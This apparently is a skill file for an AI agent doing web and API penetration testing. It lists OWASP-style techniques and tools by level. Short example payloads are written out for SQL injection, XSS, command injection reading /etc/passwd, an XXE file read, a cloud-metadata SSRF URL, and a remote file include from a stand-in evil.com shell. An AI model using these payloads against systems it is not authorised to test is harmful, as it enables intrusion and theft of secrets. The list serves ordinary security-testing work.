---
name: web-api
description: "Web application and API security testing covering OWASP Top 10 vulnerabilities, injection attacks, authentication/authorization flaws, API-specific vulnerabilities, and modern web attacks."
when_to_use: "Use when testing web applications, REST APIs, GraphQL endpoints, or any HTTP-based services. Covers the full OWASP Top 10 and beyond."
---

# Web & API Security

## Basic Techniques
- SQL injection: `' OR 1=1--`, union-based, error-based
- XSS: `<script>alert(1)</script>`, reflected, stored, DOM
- Command injection: `; ls`, `$(ls)`, `| cat /etc/passwd`
- LFI/RFI: `../../etc/passwd`, `http://evil.com/shell.php`
- CSRF: missing tokens, Referer-based validation
- IDOR: sequential ID enumeration

## Intermediate Techniques
- Blind/time-based SQLi
- SSRF: `http://169.254.169.254/` (cloud metadata)
- XXE: `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>`
- Deserialization: ysoserial, phpggc
- JWT attacks: none alg, weak secret, kid injection
- OAuth misconfiguration: open redirect, scope escalation
- GraphQL introspection and enumeration
- HTTP request smuggling: CL.TE, TE.CL

## Advanced Techniques
- HTTP/2 desync attacks
- Advanced SSRF chains: gopher:// for Redis/Memcached
- SSTI sandbox escapes
- Deserialization gadget chains
- Prototype pollution
- DOM clobbering
- PostMessage abuse
- Cache poisoning at scale
- HTTP/3 attacks

## Pro/Elite Techniques
- Browser 0-day research
- JS engine exploitation
- XSS to RCE chains
- Deserialization 0-days
- Protocol-level web server exploitation
- Custom fuzzers and differential fuzzing
- Exploit chains that survive WAF+EDR+SIEM

## Tools
- Burp Suite (Proxy, Repeater, Intruder, Scanner)
- sqlmap, ffuf, gobuster, feroxbuster
- nuclei, dalfox
- jwt_tool, jwt-cracker
- ysoserial, phpggc
- ffuf for API endpoint discovery